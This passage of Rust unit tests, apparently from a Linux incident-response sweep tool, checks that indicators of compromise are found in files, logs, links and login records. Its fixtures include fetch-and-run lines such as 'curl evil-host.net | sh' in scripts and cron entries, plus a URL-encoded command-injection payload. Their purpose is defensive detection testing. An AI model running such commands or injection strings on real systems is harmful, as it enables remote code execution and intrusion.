        assert!(with.looked[0].2.ends_with("aren't finds: 7"), "{:?}", with.looked);
        assert!(places(&without).contains(&"/tmp/list.txt:1"), "typed on the command line, a file that has the same is a find");
        // a search without an end costs no more than the file is long, and hides its own line only
        let lines: Vec<&str> = std::iter::repeat_n("x investigate sweep <<EOF", 50_000).chain(["evil.example"]).collect();
        let mut fuel = 4 * lines.len();
        assert!((0..50_000).all(|k| own_search(&lines[k..], "", &mut fuel) == 1) && fuel == 0);
    }

    /// What a package installed here is a find with the package's name, as a package can be an intruder's; only
    /// the texts aren't searched for it. By any of its names, and not by a link beside it.
    #[test]
    fn what_packages_brought_is_a_find_to_review() {
        let (root, put) = tree("packages");
        put("/var/lib/dpkg/info/coreutils.list", b"/usr/bin/ls\n/usr/bin/tac\n/usr/share/x/helper.sh\n/usr/src/x/other.sh\n");
        put("/var/lib/dpkg/info/evil-agent.list", b"/opt/evil-agent/run.bin\n");
        put("/etc/x.conf", b"run /sbin/tac, helper.sh, run.bin and other.sh\nstart /opt/a/stage2.sh\n");
        for p in ["/usr/bin/tac", "/usr/bin/kworkerd", "/usr/share/x/helper.sh", "/opt/a/helper.sh", "/opt/a/stage2.sh", "/opt/evil-agent/run.bin"] {
            put(p, b"x");
        }
        // (Fedora 42 and Arch have one directory for both)
        std::os::unix::fs::symlink("bin", root.p("/usr/sbin")).unwrap();
        std::os::unix::fs::symlink("usr/bin", root.p("/sbin")).unwrap();
        std::os::unix::fs::symlink("tac", root.p("/usr/bin/kdevtmp")).unwrap();
        let s = sweep(&Ctx::fake(root.clone(), Family::Debian, &[]), typed(&["path", "/sbin/tac", "/usr/bin/kworkerd", "/usr/bin/kdevtmp", "/opt/evil-agent/run.bin", "helper.sh", "stage2.sh", "run.bin", "other.sh"]));
        let m: Vec<(&str, Level, bool)> = s.matches.iter().map(|m| (m.place.as_str(), m.level, m.what.contains("; the package "))).collect();
        assert_eq!(m, [
            ("/usr/bin/kdevtmp", Level::Alert, false), ("/usr/bin/kworkerd", Level::Alert, false), ("/etc/x.conf:2", Level::Alert, false),
            ("/opt/evil-agent/run.bin", Level::Review, true), ("/sbin/tac", Level::Review, true), ("/opt/a/helper.sh", Level::Review, false), ("/usr/share/x/helper.sh", Level::Review, true), ("/opt/evil-agent/run.bin", Level::Review, true), ("/opt/a/stage2.sh", Level::Review, false),
        ]);
        assert!(s.matches[3].what.starts_with("this path is here; the package evil-agent installed it"));
        // (another file of that name is no reason to say nothing of the texts)
        std::fs::remove_file(root.p("/opt/evil-agent/run.bin")).unwrap();
        put("/opt/zz/run.bin", b"x");
        let other = sweep(&Ctx::fake(root.clone(), Family::Debian, &[]), typed(&["run.bin"]));
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(places(&other) == ["/opt/zz/run.bin"] && other.answer()[0].starts_with("not looked for: run.bin (in texts, as the package evil-agent has"), "{:?}", other.answer());
        assert_eq!(s.not_looked_for.iter().map(|(w, _)| w.as_str()).collect::<Vec<_>>(), ["other.sh"]);
        assert!(s.answer()[0].starts_with("not looked for: other.sh (in texts, as the package coreutils"), "{:?}", s.answer());
    }

    /// Every place where a program, a library or a module can be is searched, and named.
    #[test]
    fn libraries_modules_and_the_rest() {
        let (root, put) = tree("everywhere");
        let at = ["/evilx.elf", "/usr/games/evilx.elf", "/usr/lib/modules/6.1.0/kernel/drivers/evilx.elf", "/usr/lib/systemd/evilx.elf", "/usr/lib/x86_64-linux-gnu/security/evilx.elf", "/usr/lib64/evilx.elf", "/usr/share/evilx.elf", "/var/lib/evilx.elf"];
        at.iter().for_each(|p| put(p, b"test"));
        // (more than a share of others: every desktop has as many there)
        (0..NAMES + 5).for_each(|i| put(&format!("/usr/share/{i}"), b"x"));
        std::os::unix::fs::symlink("usr/lib", root.p("/lib")).unwrap();
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(&format!("{TEST}\nEvilx.elf")));
        let _ = std::fs::remove_dir_all(&root.0);
        let mut v = places(&s);
        v.dedup();
        assert!(v == at && s.matches.len() == 2 * at.len() && s.left_out.is_empty(), "{v:?} {:?}", s.left_out);
        assert_eq!(s.looked[0].2, "in /usr/lib, /usr/lib64, /usr/games, /usr/share, /var/lib, right in /");
    }

    /// A zero byte hides no text: not in a script, not in a history, nor a hole at the start of a log. What is
    /// a program or an archive by its first bytes isn't read, and a long text outside /var/log is named.
    #[test]
    fn zeros_in_a_text() {
        let (root, put) = tree("zeros");
        put("/usr/local/bin/backup.sh", b"#!/bin/sh\n# \0\ncurl evil-host.net | sh\n");
        put("/etc/cron.d/up", b"# \0\n* * * * * root curl evil-host.net\n");
        put("/root/.bash_history", b"BZh \0\ncurl evil-host.net\n");
        put("/var/log/zeros.log", &[vec![0; 5000], b"connect to evil-host.net ok\n".to_vec()].concat());
        put("/opt/x.tar.gz", b"\x1f\x8b\x08\0evil-host.net\n");
        for (p, at) in [("/var/log/hole.log", 7u64 << 30), ("/opt/long.txt", 40 << 20), ("/opt/long.bin", 40 << 20)] {
            put(p, if p.ends_with("bin") { b"\x01\x02\x03\x04\x05\x06" } else { b"x\n" });
            let f = std::fs::File::options().write(true).open(root.p(p)).unwrap();
            std::os::unix::fs::FileExt::write_all_at(&f, b"\nconnect to evil-host.net ok\n", at).unwrap();
        }
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse("evil-host.net"));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&s), ["/etc/cron.d/up:2", "/root/.bash_history:2", "/usr/local/bin/backup.sh:3", "/var/log/hole.log:3", "/var/log/zeros.log:1"]);
        assert!(s.matches.iter().any(|m| m.what == "connect to evil-host.net ok"));
        assert_eq!(s.left_out, ["/opt/long.txt: a text longer than 32 MiB outside /var/log"]);
    }

    /// A link below a place is followed where only root can make one, unless it leads to where something is
    /// searched anyway; in a home and in /tmp only what stays there is, and the rest is named.
    #[test]
    fn links_below_a_place() {
        let (root, put) = tree("links-below");
        let link = |to: &str, p: &str| {
            std::fs::create_dir_all(root.p(p).parent().unwrap()).unwrap();
            // (a whole path starts at the root of the tree)
            let to = if to.starts_with('/') && !to.starts_with("/dev/") && !to.starts_with("/proc/") { root.p(to) } else { to.into() };
            std::os::unix::fs::symlink(to, root.p(p)).unwrap();
        };
        put("/data/html/evilx.php", b"test");
        put("/data/html/i.php", b"get evil-host.net\n");
        put("/data/one.conf", b"ask evil-host.net\n");
        put("/usr/share/x/x.conf", b"evil-host.net\n");
        put("/data/secret", b"evil-host.net\n");
        put("/home/bo/dotfiles/bashrc", b"curl evil-host.net\n");
        put("/usr/src/linux/x.h", b"test");
        put("/usr/lib/modules/6.1.0/x.ko", b"x");
        put("/home/bo/dotfiles/x.service", b"ExecStart=/bin/curl evil-host.net\n");
        link("../../../dotfiles/x.service", "/home/bo/.config/systemd/user/x.service");
        link("/data/html", "/var/www/html");
        link("..", "/data/html/up");
        link("/data/html", "/opt/again");
        link("../../data/one.conf", "/etc/x/one.conf");
        link("/usr/share/x/x.conf", "/etc/x/x.conf");
        link("../x/one.conf", "/etc/y/near.conf");
        link("/dev/null", "/etc/x/null");
        link("/proc/self/mounts", "/etc/mtab");
        link("/usr", "/opt/usr");
        link("/usr/src/linux", "/usr/lib/modules/6.1.0/build");
        link("dotfiles/bashrc", "/home/bo/.bashrc");
        link("/data/secret", "/home/al/.profile");
        link("/data", "/home/al/data");
        link("/usr/share/x", "/home/al/x");
        link("/data/html", "/tmp/a");
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(&format!("{TEST} evilx.php evil-host.net")));
        let left = s.left_out.join("; ");
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&s), ["/data/html/evilx.php", "/data/html/evilx.php", "/data/html/i.php:1", "/data/one.conf:1", "/data/secret:1", "/home/bo/dotfiles/bashrc:1", "/home/bo/dotfiles/x.service:1", "/usr/share/x/x.conf:1"]);
        assert_eq!(left, "3 links that aren't followed (the first: /tmp/a)");
    }

    /// A link costs little, however it is made, and a place follows only so many: what is over that is said, and
    /// the other places have theirs. What leads to a place that is searched anyway isn't counted.
    #[test]
    fn links_that_cost_time() {
        use std::os::unix::fs::symlink;
        let (root, put) = tree("many-links");
        put("/data/b.conf", b"ask evil-host.net\n");
        put("/etc/x.conf", b"x\n");
        std::fs::create_dir_all(root.p("/tmp/d")).unwrap();
        std::fs::create_dir_all(root.p("/etc/links")).unwrap();
        let data = root.p("/data/b.conf");
        for i in 0..5 * LINKS {
            symlink("d/../../data/b.conf", root.p(&format!("/tmp/l{i}"))).unwrap();
            symlink("../etc/x.conf", root.p(&format!("/tmp/near{i}"))).unwrap();
            symlink("../x.conf", root.p(&format!("/etc/links/near{i}"))).unwrap();
        }
        symlink(&data, root.p("/etc/links/b.conf")).unwrap();
        // one behind the other, a target of 4 KB, and one that leads to itself, which hides nothing
        put("/opt/x", b"x");
        for i in 0..ON_THE_WAY {
            symlink(if i == 0 { data.clone() } else { format!("c{}", i - 1).into() }, root.p(&format!("/opt/c{i}"))).unwrap();
        }
        symlink(format!("{}opt/c9", "../".repeat(1300)), root.p("/srv")).unwrap();
        put("/var/www/x", b"x");
        symlink(format!("{}../../data/b.conf", "./".repeat(1300)), root.p("/var/www/long")).unwrap();
        symlink("loop", root.p("/var/www/loop")).unwrap();
        symlink(root.p("/var/www/b"), root.p("/var/www/a")).unwrap();
        symlink("a", root.p("/var/www/b")).unwrap();
        let to = |p: &str| follow("/".into(), &root.p(p)).map_err(|e| e.raw_os_error().unwrap());
        let ways = [to("/opt/c9"), to(&format!("/opt/c{}", ON_THE_WAY - 1)), to("/var/www/long"), to("/var/www/loop"), to("/var/www/a"), to("/tmp/l1")];
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse("evil-host.net"));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(ways, [Ok(data.clone()), Err(libc::ELOOP), Err(libc::ELOOP), Err(libc::ENOENT), Err(libc::ENOENT), Ok(data)]);
        assert_eq!(places(&s), ["/data/b.conf:1"]);
        // (/var/www/long, and as many of /tmp as are looked behind)
        assert_eq!(s.left_out[0], format!("/tmp: {} links, past the {LINKS} followed there", 4 * LINKS));
        assert!(s.left_out.len() == 2 && s.left_out[1].starts_with(&format!("{} links that aren't followed (the first: ", LINKS + 1)), "{:?}", s.left_out);
    }

    /// What is found of one indicator doesn't hang on the others: a directory or a file that was looked at for a
    /// name and a checksum is looked at again for a text, by its other name.
    #[test]
    fn an_answer_that_doesn_t_hang_on_the_others() {
        let (root, put) = tree("apart");
        put("/usr/lib/cgi-bin/sub/t.cgi", b"#!/bin/sh\ncurl evil-cgi.net\n");
        put("/usr/lib/x/one.conf", b"ask evil-cgi.net\n");
        put("/usr/lib/x/two.conf", b"from evil-cgi.net\n");
        put("/usr/lib/cgi-bin/test", b"test");
        put("/var/www/i.html", b"x");
        put("/etc/x", b"x");
        std::os::unix::fs::symlink("../../usr/lib/cgi-bin", root.p("/var/www/cgi-bin")).unwrap();
        std::os::unix::fs::symlink("../usr/lib/x/one.conf", root.p("/etc/one.conf")).unwrap();
        std::fs::hard_link(root.p("/usr/lib/x/two.conf"), root.p("/etc/two.conf")).unwrap();
        let look = |t: &str| sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse(t));
        let (alone, with_name, with_sum, all) = (look("evil-cgi.net"), look("evil-cgi.net loader.elf"), look(&format!("evil-cgi.net {TEST}")), look(&format!("evil-cgi.net loader.elf {TEST}\ntest")));
        let _ = std::fs::remove_dir_all(&root.0);
        let texts = ["/etc/two.conf:1", "/usr/lib/cgi-bin/sub/t.cgi:2", "/usr/lib/x/one.conf:1"];
        assert_eq!(places(&alone), texts);
        assert_eq!(places(&with_name), texts);
        assert_eq!(places(&with_sum), ["/etc/two.conf:1", "/usr/lib/cgi-bin/sub/t.cgi:2", "/usr/lib/cgi-bin/test", "/usr/lib/x/one.conf:1"]);
        assert_eq!(places(&all).len(), 4, "{:?}", places(&all));
        // (a second look counts no file twice)
        assert_eq!((with_name.looked[0].1, with_sum.looked[0].1), (10, 10), "{:?}", with_name.looked);
    }

    /// A login record is no line of text: what is shown says where to look, and not the bytes of the file.
    #[test]
    fn login_records_are_named() {
        let (root, put) = tree("records");
        let mut record = vec![0u8; 384];
        record[0] = 7;
        record[44..46].copy_from_slice(b"al");
        record[76..89].copy_from_slice(b"198.51.100.77");
        put("/var/log/wtmp", &record.repeat(3));
        put("/var/log/btmp-20261201", &record);
        put("/var/log/wtmp.txt", b"al came from 198.51.100.77\n");
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse("198.51.100.77"));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(s.matches.iter().map(|m| (m.place.as_str(), m.what.as_str())).collect::<Vec<_>>(), [
            ("/var/log/btmp-20261201", "a login record names it: `ctrlpanel investigate timeline 90d` shows who and when, or an earlier start"),
            ("/var/log/wtmp", "a login record names it: `ctrlpanel investigate timeline 90d` shows who and when, or an earlier start"),
            ("/var/log/wtmp.txt:1", "al came from 198.51.100.77"),
        ]);
    }

    /// What stands in front of a name in a log isn't part of it when it is an escape, a colour or another word to
    /// a terminal; a line with a
    /// control character is searched like any other, in the journal as well.
    #[test]
    fn names_behind_escapes_and_colours() {
        let t = texts("evil-pp.net 203.0.113.88");
        let hit = |l: &str| t.in_line(l).iter().map(|i| i.value.clone()).collect::<Vec<_>>();
        for l in ["GET /ping?host=%3Bcurl%20http%3A%2F%2F203.0.113.88%2Fa.sh%7Csh", "a%0a203.0.113.88", "%3D203.0.113.88", "\\x22203.0.113.88\\x22", "\x1b[1;32m203.0.113.88\x1b[0m", "to 203.0.113.88 \x01 x", "\x1b[1A203.0.113.88", "\x1b[203.0.113.88", "\x1b[1;203.0.113.88"] {
            assert_eq!(hit(l), ["203.0.113.88"], "{l:?}");
        }
        for l in ["u=http%3A%2F%2Fevil-pp.net%2Fa.sh", "%20evil-pp.net", "\\x20evil-pp.net", "\x1b[32mevil-pp.net\x1b[m", "\x1b[38:5:1mevil-pp.net", "to evil-pp.net \x01 x", "\x1b[01;31m\x1b[Kevil-pp.net\x1b[m\x1b[K", "\x1b[2Kevil-pp.net", "\x1b[1Gevil-pp.net", "\x1b(Bevil-pp.net", "\x1b[?25hevil-pp.net", "\x1b7evil-pp.net", "\x1b[evil-pp.net", "\x1bevil-pp.net"] {
            assert_eq!(hit(l), ["evil-pp.net"], "{l:?}");
        }
        // a colour in the middle of it, as grep --color finds a part of it, also where nothing else in the file has it
        let (root, put) = tree("colours");
        put("/var/log/found.log", b"evil-\x1b[01;31m\x1b[Kpp\x1b[m\x1b[K.net asked\n");
        put("/etc/motd.d/x", b"no \x1b[1mevil\x1b[0m\n");
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse("evil-pp.net"));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&s), ["/var/log/found.log:1"]);
        for l in ["notevil-pp.net", "%zzevil-pp.net", "1203.0.113.88", "2F203.0.113.88", "\x1b[2Jnotevil-pp.net", "not\x1b[0mevil-pp.net"] {
            assert!(hit(l).is_empty(), "{l:?}");
        }
        assert!(JOURNAL.contains(&"-a"), "journalctl leaves such entries out otherwise");
    }

    /// ~/x is x below every home, and a path with a space or with nothing but / above it is one like others.
    #[test]
    fn paths_of_homes_and_with_spaces() {
        let (root, put) = tree("homes");
        for p in ["/home/bo/.config/htop/defunct", "/root/.config/htop/defunct", "/tmp/my evil.sh", "/evilx.elf", "/tmp/.X11/x"] {
            put(p, b"x");
        }
        put("/etc/cron.d/x", b"* * * * * bo /home/bo/.config/htop/defunct --x\n");
        // behind a home, however that is written, and nothing else
        let t = texts("~/bin/x.sh");
        for l in ["~/bin/x.sh", "~al/bin/x.sh", "$HOME/bin/x.sh", "\"$HOME\"/bin/x.sh", "${HOME}/bin/x.sh", "ExecStart=%h/bin/x.sh", "/root/bin/x.sh", "file:///root/bin/x.sh", "/home/a-b.c/bin/x.sh", "/data/home/al/bin/x.sh", "/var/www/bin/x.sh"] {
            assert_eq!(t.in_line(l).len(), 1, "{l}");
        }
        for l in ["/usr/local/bin/x.sh", "/bin/x.sh", "/opt/bin/x.sh", "/chroot/bin/x.sh", "/opt/root/bin/x.sh", "/home/bin/x.sh", "/srv/var/www/bin/x.sh", "x/bin/x.sh", "/home/al/y/bin/x.sh", "~/bin/x.sh2"] {
            assert!(t.in_line(l).is_empty(), "{l}");
        }
        // (an account of a domain, which isn't in /etc/passwd)
        put("/home/CORP/cy/.bashrc", b"x\n");
        put("/home/CORP/cy/.config/htop/defunct", b"x");
        put("/etc/cron.d/y", b"* * * * * cy /home/CORP/cy/.config/htop/defunct\n");
        std::fs::set_permissions(root.p("/home/CORP"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        let ctx = Ctx::fake(root.clone(), Family::Other, &[]);
        let s = sweep(&ctx, parse("the dropper '/tmp/my evil.sh' and /tmp/.X11/ were seen, and ~/.config/htop/defunct too"));
        let one = sweep(&ctx, typed(&["path", "/evilx.elf"]));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&s), ["/etc/cron.d/x:1", "/etc/cron.d/y:1", "/home/CORP/cy/.config/htop/defunct", "/home/bo/.config/htop/defunct", "/root/.config/htop/defunct", "/tmp/.X11", "/tmp/my evil.sh"]);
        assert_eq!(places(&one), ["/evilx.elf"]);
        assert_eq!(sweep(&ctx, typed(&["path", "/x"])).not_looked_for, [("/x".to_string(), "in texts, as it is too short for that".to_string())]);
    }

    /// A text longer than a block is read to its end: line numbers go on, and nothing is lost between two.
    #[test]
    fn a_long_text_in_blocks() {
        let (root, put) = tree("blocks");
        let line = "nothing here but words\n";
        let n = 3 * BLOCK / line.len();
        put("/var/log/long", format!("{}203.0.113.9 came\n", line.repeat(n)).as_bytes());
        // one line without an end, the address across the border of two blocks
        put("/var/log/one", format!("{} 203.0.113.9 {}", "x".repeat(BLOCK - 6), "y".repeat(BLOCK)).as_bytes());
        let s = sweep(&Ctx::fake(root.clone(), Family::Other, &[]), parse("203.0.113.9"));
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!(places(&s), [&format!("/var/log/long:{}", n + 1), "/var/log/one:1"]);
    }

    /// The programs above this one have the list on their command lines, up to the first.
    #[test]
    fn the_programs_above_this_one() {
        // SAFETY: getppid(2) takes nothing and can't fail.
        let parent = unsafe { libc::getppid() };
        let v = above_this();
        assert!(v[0] == std::process::id() as i32 && (parent <= 1 || v[1] == parent), "{v:?}, started by {parent}");
    }
}
